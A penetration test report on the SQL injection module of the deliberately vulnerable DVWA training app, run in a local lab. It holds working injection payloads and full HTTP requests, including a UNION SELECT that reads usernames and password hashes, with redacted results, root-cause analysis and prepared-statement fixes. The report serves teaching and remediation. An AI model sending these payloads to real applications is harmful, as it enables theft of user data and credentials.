# SQL Injection – Penetration Test Report

**Target:** Damn Vulnerable Web Application (DVWA) v1.10 *Development* – SQL Injection module
**Endpoint:** `http://127.0.0.1:8080/vulnerabilities/sqli/`
**Scope:** Security levels `Low`, `Medium`, `High`
**Tester:** `zer0-sCripTF` (Team Lead; SQL Injection / Blind SQL Injection owner)
**Evidence capture window:** 2026-12-06 to 2026-12-08
**Report version:** 1.0
**Classification:** Authorized local lab assessment

> This report documents tests that were **already performed manually** by the tester. No new exploitation was carried out to produce this document; it consolidates the existing captured requests, screenshots, and results.

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Scope and Lab Environment](#2-scope-and-lab-environment)
3. [Testing Methodology](#3-testing-methodology)
4. [Security Level Results](#4-security-level-results)
5. [Baseline Requests](#5-baseline-requests)
6. [Modified Requests](#6-modified-requests)
7. [Actual Observed Responses](#7-actual-observed-responses)
8. [Root Cause Analysis](#8-root-cause-analysis)
9. [Impact](#9-impact)
10. [CVSS v3.1 Score](#10-cvss-v31-score)
11. [Remediation](#11-remediation)
12. [Evidence References](#12-evidence-references)
13. [Consolidated Test Matrix](#13-consolidated-test-matrix)

---

## 1. Executive Summary

### 1.1 Overview

A SQL Injection assessment was performed against the **SQL Injection** module of Damn Vulnerable Web Application (DVWA) v1.10 *Development*, running in a local Podman-hosted lab. The module exposes a *"User ID"* lookup at `/vulnerabilities/sqli/` that accepts an identifier and returns the matching first name and surname from the `users` table.

All three requested DVWA security levels — **Low**, **Medium**, and **High** — were tested manually. Burp Suite was used to intercept and modify requests, including the Medium-level POST request that is otherwise constrained by a client-side dropdown.

The vulnerability is **confirmed at all three levels**: user-controlled input reaches a SQL statement without parameterization. The Low and Medium levels allow Boolean-based extraction of every row in the `users` table; the High level additionally allows a `UNION`-based read of the `user` and `password` columns, exposing account password hashes in the local lab.

### 1.2 Scope

| Item | Detail |
|---|---|
| Application | DVWA v1.10 *Development* |
| Module | SQL Injection (`/vulnerabilities/sqli/`) |
| Levels tested | Low, Medium, High |
| Authentication | Authenticated session (`admin`, default synthetic lab account) |
| Test type | Manual black-box exploitation + source-assisted root-cause analysis |
| Environment | Authorized local Podman lab only (`127.0.0.1`) |
| In scope | The local DVWA instance and its SQL Injection module only |

### 1.3 Overall Risk Rating

| Rating | Value |
|---|---|
| **Overall risk** | **Medium** |
| **CVSS v3.1** | **6.5 – Medium** |
| **Vector** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |

**Rating rationale:** An authenticated remote user can inject SQL syntax into the `id` parameter and read arbitrary data from the application database, including the `users` table and its password hashes. The score is deliberately conservative: only **confidentiality** impact (`C:H`) is counted because no data modification (`I:N`) or denial of service (`A:N`) was demonstrated in the captured tests. Section 10 explains each metric. If write access or authentication bypass were later demonstrated, the score would rise.

> **Important:** The DVWA "security level" is a teaching control, not a security boundary. Higher levels increase the effort required to deliver a payload; they do not remove the underlying defect. All three levels were confirmed injectable.

### 1.4 Key Takeaways

- **All three levels are vulnerable to SQL injection**, confirming that the defect is architectural rather than a single missing filter.
- **Low** concatenates `$_REQUEST['id']` directly into a quoted SQL string. A single quote produces a verbose MariaDB error, and `1' OR '1'='1` returns all five user records.
- **Medium** moves to a POST request and a client-side dropdown, then applies `mysqli_real_escape_string()`. The identifier is still used as an **unquoted numeric** value, so `1 OR 1 = 1` bypasses the escaping and returns all records.
- **High** stores the identifier in `$_SESSION['id']` via `session-input.php` and concatenates it into a quoted query without parameterization. A `UNION SELECT` reads the `user` and `password` columns.
- **Root cause:** user-controlled data is concatenated into SQL and executed as code. Escaping is not a substitute for parameterized queries.
- **Remediation:** prepared statements with bound parameters are the primary fix. Input validation, generic error handling, and least-privilege database accounts are supporting controls, not replacements.

### 1.5 Level Summary

| Level | Input mechanism | Filter / constraint | Example payload | Observed result | Status |
|---|---|---|---|---|---|
| Low | `GET` / `$_REQUEST['id']` | None | `1' OR '1'='1` | 5 user records returned | **Verified (tester)** |
| Medium | `POST` / client-side select | `mysqli_real_escape_string()` on an unquoted numeric value | `1 OR 1 = 1` | 5 user records returned | **Verified (tester)** |
| High | Session / `$_SESSION['id']` | None on the session value | `1' UNION SELECT user, password FROM users #` | 5 usernames + password hashes (hashes redacted) | **Verified (tester)** |

> **Status vocabulary.** *Verified (tester)* means the behaviour is visible in the sanitized evidence and matches the tester's report. It does **not** yet satisfy the team's full *Confirmed* gate in `docs/METHODOLOGY.md`, which requires independent second-member review. Reviewer sign-off is still pending.

---

## 2. Scope and Lab Environment

### 2.1 Application and Network

| Property | Value |
|---|---|
| Application | Damn Vulnerable Web Application (DVWA) v1.10 *Development* |
| Base URL | `http://127.0.0.1:8080/` |
| Module | SQL Injection |
| Endpoint | `/vulnerabilities/sqli/` |
| Page function | *User ID* lookup returning first name and surname |
| HTTP method | `GET` (Low); `POST` (Medium); session-backed `GET` (High) |
| Parameters | `id` (identifier), `Submit` (submit button) |
| Authentication | Required; synthetic lab account `admin` |

### 2.2 Deployment Reality vs. Planning Documents

The lab was deployed with **Podman**, bound to loopback at `http://127.0.0.1:8080`. This differs from two older planning documents:

| Document | Stated | Actual lab |
|---|---|---|
| `AGENTS.md` | Docker Compose | Podman |
| `docs/SCOPE_AND_RULES_OF_ENGAGEMENT.md` | `http://127.0.0.1:4280` | `http://127.0.0.1:8080` |

This report records the **actual observed environment** (Podman, port `8080`). The planning documents were not modified as part of this deliverable; the discrepancy is noted so reviewers can reconcile it separately.

### 2.3 Server-Side Sources Reviewed

The DVWA module ships one implementation per security level. The relevant files inside the container are:

```
/var/www/html/vulnerabilities/sqli/source/low.php
/var/www/html/vulnerabilities/sqli/source/medium.php
/var/www/html/vulnerabilities/sqli/source/high.php
```

The High level additionally uses:

```
/var/www/html/vulnerabilities/sqli/session-input.php
```

The root-cause analysis in Section 8 is based on the tester's source review of these files and the observed request/response behaviour.

### 2.4 Testing Boundaries

- Testing was performed **only** against the locally hosted, authorized DVWA lab.
- Only the minimum data needed to demonstrate the finding was read. No bulk database dump, no file writes, no destructive statements, and no outbound connections were performed.
- Password hashes observed at the High level were **redacted from the committed evidence** and are not reproduced in this report.
- Cookies and session identifiers are redacted from every committed capture.

---

## 3. Testing Methodology

### 3.1 Approach

The assessment combined manual black-box testing with a targeted review of the DVWA source files:

1. **Black-box testing** — submit identifiers and payloads through the module and inspect the returned rows or error output.
2. **Request manipulation** — intercept requests in Burp Suite to bypass client-side controls (notably the Medium-level dropdown).
3. **Source-assisted analysis** — read the level implementations to explain why each payload succeeds and to derive remediation.

### 3.2 Test Procedure

1. Authenticate to DVWA and establish a session.
2. Set the active security level (`low`, `medium`, `high`) and confirm it via the on-page banner.
3. Submit a benign baseline identifier (`id=1`) and record the normal response.
4. At Low, submit a single quote (`1'`) to test error handling.
5. Submit a Boolean payload (`1' OR '1'='1`) and record the number of rows returned.
6. At Medium, intercept the POST request and replace the dropdown value with `1 OR 1 = 1`.
7. At High, use `session-input.php` to place a `UNION SELECT` payload into `$_SESSION['id']`, then load the module.
8. Capture sanitized evidence for each step and map it to the test matrix.

### 3.3 Tools

| Tool | Purpose |
|---|---|
| Burp Suite (Proxy / Repeater) | Request interception and manipulation, including the Medium POST body |
| Web browser | Manual interaction and result capture |
| DVWA v1.10 *Development* | Target application |
| Source review | Explanation of filtering and query construction |

### 3.4 Evidence Handling

- Only **sanitized** screenshots are committed. Session cookies are redacted; the five password hashes in the High-level capture are blacked out.
- Raw Burp project files and unredacted captures are **not** committed, in line with `evidence/README.md`.
- Each finding maps to stable evidence IDs (`REQ-`, `SCR-`) in Section 12.

### 3.5 Result Status Definitions

| Status | Meaning in this report |
|---|---|
| **Verified (tester)** | Behaviour reproduced by the tester and visible in sanitized evidence |
| **Reported** | Tester-reported result that is not fully visible in the committed evidence |
| **Partial** | Evidence shows part of the interaction (e.g. request or headers) but not the complete result |

Independent reviewer sign-off is still required before any item is promoted to the team's **Confirmed** status.

---

## 4. Security Level Results

| Level | Query construction (observed) | Constraint applied | Why it fails | Confirmed behaviour |
|---|---|---|---|---|
| **Low** | Quoted string built from `$_REQUEST['id']` | None | Direct concatenation into SQL | Error disclosure + Boolean `OR` returns all rows |
| **Medium** | Numeric value built from `$_POST['id']` | `mysqli_real_escape_string()` | Escaping does not validate a numeric context; no quotes are needed | `1 OR 1 = 1` returns all rows |
| **High** | Quoted string built from `$_SESSION['id']` | None on the stored session value | Session input is trusted and concatenated | `UNION SELECT` reads `user` and `password` |

**Common defect:** in every level, the identifier is treated as SQL syntax rather than as a bound value. The DVWA level implementations change *where* the input comes from and *what* superficial filter is applied, but never separate code from data.

---

## 5. Baseline Requests

The following requests are **representative reconstructions** of the captured sessions. The cookie value is redacted; header ordering and incidental headers may differ from the original capture.

### 5.1 Low – Baseline

```http
GET /vulnerabilities/sqli/?id=1&Submit=Submit HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<REDACTED>; security=low
```

Expected normal behaviour: return the record for user ID `1`.

### 5.2 Medium – Baseline

```http
POST /vulnerabilities/sqli/ HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<REDACTED>; security=medium

id=1&Submit=Submit
```

Expected normal behaviour: return the record for user ID `1`. The form presents a client-side dropdown containing values 1–5.

### 5.3 High – Baseline

The High level reads the identifier from the session. The baseline was set through the helper page:

```http
POST /vulnerabilities/sqli/session-input.php HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<REDACTED>; security=high

id=3&Submit=Submit
```

Followed by:

```http
GET /vulnerabilities/sqli/ HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<REDACTED>; security=high
```

Expected normal behaviour: return the record for user ID `3`.

---

## 6. Modified Requests

### 6.1 Low – Error Probe

```http
GET /vulnerabilities/sqli/?id=1%27&Submit=Submit HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<REDACTED>; security=low
```

Payload: `1'`

### 6.2 Low – Boolean Injection

```http
GET /vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<REDACTED>; security=low
```

Payload: `1' OR '1'='1`

### 6.3 Medium – Numeric Boolean Injection

```http
POST /vulnerabilities/sqli/ HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<REDACTED>; security=medium

id=1 OR 1 = 1&Submit=Submit
```

Payload: `1 OR 1 = 1`

The client-side dropdown was bypassed by intercepting the POST request in Burp Suite and replacing the submitted value.

### 6.4 High – UNION Injection via Session

```http
POST /vulnerabilities/sqli/session-input.php HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<REDACTED>; security=high

id=1' UNION SELECT user, password FROM users #&Submit=Submit
```

Followed by:

```http
GET /vulnerabilities/sqli/ HTTP/1.1
Host: 127.0.0.1:8080
Cookie: PHPSESSID=<REDACTED>; security=high
```

Payload: `1' UNION SELECT user, password FROM users #`

---

## 7. Actual Observed Responses

### 7.1 Low – Baseline

The module returned the expected record:

```
ID: 1
First name: admin
Surname: admin
```

Evidence: `REQ-001-sqli-low-baseline.png` (request), `SCR-001-sqli-low-baseline.png` (result).

### 7.2 Low – Error Probe

Submitting `1'` produced a **verbose MariaDB SQL syntax error** in the response. The application exposed database error text through `mysqli_error()`, including the failing SQL fragment and server-side source location.

This is both a SQL injection indicator and an information-disclosure issue: error output helps an attacker refine payloads and reveals internal paths.

Evidence: `SCR-002-sqli-low-error.png`.

### 7.3 Low – Boolean Injection

`1' OR '1'='1` returned **five user records**:

| ID (echoed payload) | First name | Surname |
|---|---|---|
| `1' OR '1'='1` | admin | admin |
| `1' OR '1'='1` | Gordon | Brown |
| `1' OR '1'='1` | Hack | Me |
| `1' OR '1'='1` | Pablo | Picasso |
| `1' OR '1'='1` | Bob | Smith |

The `ID` field echoes the injected value, confirming the input is reflected into the query and the result set.

Evidence: `SCR-003-sqli-low-exploit.png`.

### 7.4 Medium – Baseline

The baseline lookup returned the record for user ID `1` (`admin` / `admin`). The Medium-level form presents a dropdown rather than a free-text field.

Evidence: `SCR-004-sqli-medium-baseline.png` (intercepted POST request), `SCR-008-sqli-medium-baseline-result.png` (result page at Medium).

### 7.5 Medium – Numeric Boolean Injection

After intercepting and modifying the POST body to `id=1 OR 1 = 1`, the module returned **five user records** with the same names as the Low-level result. The client-side restriction was fully bypassed because the server trusted the submitted value.

Evidence: `SCR-005-sqli-medium-exploit.png`.

### 7.6 High – Baseline

With the session identifier set to `3`, the module returned:

```
ID: 3
First name: Hack
Surname: Me
```

Evidence: `SCR-006-sqli-high-baseline.png`.

### 7.7 High – UNION Injection

The `UNION SELECT user, password FROM users #` payload returned five usernames together with their corresponding password values. The usernames observed were:

```
admin
gordonb
1337
pablo
smithy
```

The password column contained **unsalted MD5 hashes**. All five hash values have been blacked out in the committed screenshot and are **not reproduced** in this report.

Evidence: `SCR-007-sqli-high-exploit.png` (hashes redacted).

> **Note on the first row.** The High-level capture shows the original query row (`admin` / `admin`) followed by the five `UNION` rows. The original row is expected: the base query still returns its own record before the appended `UNION` rows.

---

## 8. Root Cause Analysis

### 8.1 Direct Concatenation of Data into SQL

In all three levels, the identifier is interpolated into a SQL string and executed. The database receives one string in which the boundary between *code* and *data* has already been erased. Any quote, Boolean operator, comment marker, or `UNION` keyword in the input is therefore interpreted by the SQL parser.

### 8.2 Low Level

`$_REQUEST['id']` is placed directly inside a quoted SQL string. No validation, casting, or escaping is applied. A single quote terminates the string literal, and the remainder of the input becomes SQL syntax. This explains both the verbose error (`1'`) and the Boolean `OR` success (`1' OR '1'='1`).

### 8.3 Medium Level

The Medium level moves the request to `POST` and constrains the browser UI with a dropdown. It then applies `mysqli_real_escape_string()` to the submitted value. This is insufficient for two reasons:

1. **The identifier is used in a numeric context.** No string delimiters are required, so escaping quote characters does not prevent injection.
2. **Client-side controls are not security controls.** Intercepting the POST request bypasses the dropdown entirely.

`mysqli_real_escape_string()` is an escaping helper, not an input validator. It does not guarantee that the value is an integer.

### 8.4 High Level

The High level stores the identifier in `$_SESSION['id']` through `session-input.php`. The session value is then concatenated into a quoted query without parameterization. Because the value is stored server-side, it may appear "trusted", but it originated from user input and was never validated or bound. The `UNION SELECT` succeeds because the injected `SELECT` has the same column count and compatible types.

### 8.5 Contributing Factors

| Factor | Effect |
|---|---|
| Verbose database errors (`mysqli_error()`) | Leaks SQL structure and server paths; accelerates exploitation |
| No parameterized queries at any level | The defect persists across all security levels |
| Trusting session data | High level treats stored input as safe |
| Over-privileged database account | The application account can read the entire `users` table |
| Unsalted MD5 password storage | Exposed hashes are fast to crack offline |
| Client-side-only restriction (Medium) | Provides no server-side assurance |

### 8.6 What the DVWA Levels Actually Change

The levels change the *delivery mechanism* (GET → POST → session) and add superficial filters. They do not change the fundamental pattern: **string concatenation of user input into executable SQL**. That is why the same class of payload succeeds at every level.

---

## 9. Impact

### 9.1 Confidentiality (High)

An authenticated attacker can read arbitrary data reachable by the application's database account. In the captured tests this included:

- All rows of the `users` table (usernames, first names, surnames).
- The `password` column, which contained unsalted MD5 hashes.

With a `UNION`-based primitive, the same technique can be extended to enumerate the schema and read other tables the application account can access. The demonstrated impact is therefore **high confidentiality loss**, bounded only by database privileges.

### 9.2 Integrity and Availability (Not Demonstrated)

The captured tests did **not** demonstrate data modification, authentication bypass, file writes, or denial of service. The CVSS score in Section 10 therefore records `I:N` and `A:N`. This is a statement about the evidence, not a claim that the application is immune to those outcomes.

### 9.3 Credential and Account Risk

The High-level result exposed unsalted MD5 password hashes. MD5 is fast to brute-force and unsuitable for password storage. Even though the hashes are redacted from the committed evidence, their exposure in the lab demonstrates that a real deployment would risk offline credential recovery and subsequent account takeover.

### 9.4 Lab Context

The lab is loopback-only and contains synthetic DVWA data. The practical risk in this environment is therefore contained. The rating reflects the **vulnerability class and its demonstrated capability**, which would carry materially higher business impact in a production deployment with real accounts and data.

---

## 10. CVSS v3.1 Score

**Score: 6.5 (Medium)**
**Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`**

| Metric | Value | Justification |
|---|---|---|
| Attack Vector (AV) | **N** – Network | The module is reached over HTTP; no physical or local access is required. |
| Attack Complexity (AC) | **L** – Low | Simple, well-known payloads succeed with no race condition or special configuration. |
| Privileges Required (PR) | **L** – Low | A valid authenticated session is required. In DVWA this is the synthetic `admin` account; in a real deployment it represents any low-privileged authenticated user. |
| User Interaction (UI) | **N** – None | The attacker sends the requests directly; no victim action is needed. |
| Scope (S) | **U** – Unchanged | The database access stays within the application's security authority. |
| Confidentiality (C) | **H** – High | Arbitrary read of the `users` table, including password hashes, plus schema enumeration potential. |
| Integrity (I) | **N** – None | No data modification was demonstrated in the captured tests. |
| Availability (A) | **N** – None | No denial-of-service or availability impact was demonstrated. |

### 10.1 Why This Is Conservative

The score counts **only the impact that the evidence supports**. A `UNION`-based read is a confidentiality primitive; the tests did not attempt `INSERT`, `UPDATE`, `DELETE`, file writes, or authentication bypass. Counting integrity or availability impact without evidence would inflate the rating and violate the team's methodology.

If a follow-up test demonstrated data modification or authentication bypass, the vector would move toward `C:H/I:H/A:N` or higher, and the score would rise accordingly. That is a **future** assessment, not part of this report.

---

## 11. Remediation

### 11.1 Primary Fix — Parameterized Queries (Prepared Statements)

The only reliable fix is to separate SQL code from data using bound parameters. The identifier must never be concatenated into the query string.

**mysqli (integer identifier):**

```php
$id = filter_input(INPUT_GET, 'id', FILTER_VALIDATE_INT);
if ($id === false || $id === null) {
    http_response_code(400);
    exit('Invalid user ID.');
}

$stmt = $db->prepare('SELECT first_name, last_name FROM users WHERE user_id = ?');
$stmt->bind_param('i', $id);
$stmt->execute();
$result = $stmt->get_result();

while ($row = $result->fetch_assoc()) {
    // render first_name / last_name
}

$stmt->close();
```

**PDO (named parameter):**

```php
$stmt = $pdo->prepare(
    'SELECT first_name, last_name FROM users WHERE user_id = :id'
);
$stmt->execute([':id' => $id]);
```

For the High level, the same rule applies to the session value:

```php
$id = filter_var($_SESSION['id'] ?? null, FILTER_VALIDATE_INT);
if ($id === false || $id === null) {
    http_response_code(400);
    exit('Invalid user ID.');
}
// bind $id with a prepared statement
```

Parameterization removes the injection channel regardless of whether the value arrives via `GET`, `POST`, or the session.

### 11.2 Input Validation (Defence in Depth)

Validation is **not** a substitute for parameterization, but it reduces the attack surface:

- Treat the identifier as an integer: `FILTER_VALIDATE_INT` or an explicit `ctype_digit()` check.
- Reject unexpected types and out-of-range values before the query.
- For enumerated inputs, use an allowlist (e.g. only IDs 1–5 where that is the business rule).
- Never rely on client-side dropdowns or JavaScript validation as a security control.

### 11.3 Output and Error Handling

- Disable verbose error display in production (`display_errors = Off`).
- Configure `mysqli_report(MYSQLI_REPORT_ERROR | MYSQLI_REPORT_STRICT)` and catch exceptions.
- Log detailed errors server-side only; return a generic message to the client.
- Avoid echoing user input back into the page (the DVWA `ID:` field reflects the payload).

### 11.4 Least-Privilege Database Access

- Use a dedicated application account with only the privileges it needs (typically `SELECT` on specific tables).
- Do **not** grant `FILE`, `PROCESS`, `SUPER`, or broad schema privileges to the web application account.
- Separate accounts for read-only and read-write functions where possible.
- Restrict the account to the application schema rather than the whole server.

### 11.5 Additional Hardening

- Replace unsalted MD5 password storage with a modern password-hashing function (`password_hash()` with `PASSWORD_ARGON2ID` or `PASSWORD_BCRYPT`).
- Add a web application firewall or query allowlisting as a compensating control, not as the primary fix.
- Apply rate limiting and alerting on anomalous query patterns.
- Harden session handling (HttpOnly, Secure, SameSite cookies; session rotation on login).
- Adopt secure code review and SAST rules that flag string-concatenated SQL.

### 11.6 Verification After Remediation

1. Re-run every payload in Section 13 against the patched build.
2. Confirm that `1'`, `1' OR '1'='1`, `1 OR 1 = 1`, and the `UNION SELECT` payload no longer alter the result set or produce SQL errors.
3. Confirm that invalid identifiers return a generic validation message, not a database error.
4. Confirm the database account cannot read tables outside its intended scope.
5. Record the retest with new evidence IDs and the team's result vocabulary.

### 11.7 Level Comparison

| Level | Root cause | Required fix |
|---|---|---|
| Low | `$_REQUEST['id']` concatenated into a quoted query | Prepared statement + integer validation |
| Medium | Unquoted numeric value; escaping mistaken for validation | Prepared statement + integer validation; remove reliance on the dropdown |
| High | `$_SESSION['id']` concatenated into a quoted query | Prepared statement + validate the session value on write and on read |

---

## 12. Evidence References

All committed evidence is sanitized. Raw captures and Burp project files remain outside the repository.

### 12.1 SQL Injection Evidence Index

| Evidence ID | File | Level | Type | Demonstrates | Sanitization |
|---|---|---|---|---|---|
| `REQ-001` | [REQ-001-sqli-low-baseline.png](./REQ-001-sqli-low-baseline.png) | Low | Request capture (Burp) | Baseline `GET id=1` request | `PHPSESSID` redacted |
| `SCR-001` | [SCR-001-sqli-low-baseline.png](./SCR-001-sqli-low-baseline.png) | Low | Browser screenshot | Baseline result: `admin` / `admin` | None required |
| `SCR-002` | [SCR-002-sqli-low-error.png](./SCR-002-sqli-low-error.png) | Low | Browser screenshot | Verbose MariaDB syntax error from `1'` | None required |
| `SCR-003` | [SCR-003-sqli-low-exploit.png](./SCR-003-sqli-low-exploit.png) | Low | Browser screenshot | `1' OR '1'='1` returns 5 records | None required |
| `SCR-004` | [SCR-004-sqli-medium-baseline.png](./SCR-004-sqli-medium-baseline.png) | Medium | Request capture (Burp) | Intercepted `POST id=1` baseline | `PHPSESSID` redacted |
| `SCR-005` | [SCR-005-sqli-medium-exploit.png](./SCR-005-sqli-medium-exploit.png) | Medium | Browser screenshot | `1 OR 1 = 1` returns 5 records | None required |
| `SCR-006` | [SCR-006-sqli-high-baseline.png](./SCR-006-sqli-high-baseline.png) | High | Browser screenshot | Session baseline ID 3 → `Hack` / `Me` | None required |
| `SCR-007` | [SCR-007-sqli-high-exploit.png](./SCR-007-sqli-high-exploit.png) | High | Browser screenshot | `UNION SELECT` returns usernames + password hashes | **5 hashes blacked out** |
| `SCR-008` | [SCR-008-sqli-medium-baseline-result.png](./SCR-008-sqli-medium-baseline-result.png) | Medium | Browser screenshot | Medium baseline result page (`admin` / `admin`) | None required |

### 12.2 Evidence Limitations (Honest Coverage)

| Limitation | Detail |
|---|---|
| Password hashes | Present in the High-level capture but blacked out before commit; the original stays outside Git. |
| Medium baseline split across two captures | `SCR-004` shows the request; `SCR-008` shows the result page. They are separate screenshots of the same baseline. |
| Reconstructed HTTP examples | Section 5 and 6 requests are representative reconstructions; incidental headers and ordering may differ from the originals. |
| No raw traffic committed | Burp project files and HAR exports are intentionally excluded per `evidence/README.md`. |
| Independent review pending | Behaviour is tester-verified; a second member has not yet signed off. |

### 12.3 What Is Not Claimed

- No data modification, authentication bypass, file write, or denial of service is claimed.
- No finding is extrapolated to other modules.
- No password hash values are reproduced in this report.
- No new exploitation was performed to create this document.

---

## 13. Consolidated Test Matrix

| Test ID | Level | Test | Baseline | Payload | Expected | Observed | Status | Evidence |
|---|---|---|---|---|---|---|---|---|
| `SQLI-L-01` | Low | Baseline lookup | `id=1` | — | Return user 1 | `admin` / `admin` | Verified (tester) | `REQ-001`, `SCR-001` |
| `SQLI-L-02` | Low | Error probe | `id=1` | `1'` | SQL error or safe rejection | Verbose MariaDB syntax error | Verified (tester) | `SCR-002` |
| `SQLI-L-03` | Low | Boolean OR | `id=1` | `1' OR '1'='1` | Only user 1 | 5 records returned | Verified (tester) | `SCR-003` |
| `SQLI-M-01` | Medium | Baseline lookup | `id=1` (POST) | — | Return user 1 | `admin` / `admin` | Verified (tester) | `SCR-004`, `SCR-008` |
| `SQLI-M-02` | Medium | Numeric OR bypass | `id=1` (POST) | `1 OR 1 = 1` | Only user 1 | 5 records returned | Verified (tester) | `SCR-005` |
| `SQLI-H-01` | High | Session baseline | `id=3` (session) | — | Return user 3 | `Hack` / `Me` | Verified (tester) | `SCR-006` |
| `SQLI-H-02` | High | UNION data read | `id=3` (session) | `1' UNION SELECT user, password FROM users #` | Only user 3 | 5 usernames + password hashes (redacted) | Verified (tester) | `SCR-007` |

### 13.1 Coverage Summary

| Metric | Count |
|---|---|
| Security levels tested | 3 of 3 (Low, Medium, High) |
| Test cases executed | 7 |
| Test cases verified in evidence | 7 |
| Confirmed injectable levels | 3 of 3 |
| Independent reviewer sign-off | Pending |

### 13.2 Reviewer Checklist

- [ ] Reproduce `SQLI-L-03` and confirm 5 records.
- [ ] Reproduce `SQLI-M-02` via an intercepted POST.
- [ ] Reproduce `SQLI-H-02` and confirm the result columns, without recording hash values.
- [ ] Confirm `SCR-007` contains no readable password hashes.
- [ ] Confirm no cookie or session value is readable in any committed image.
- [ ] Agree the CVSS vector and the confidentiality-only rationale.
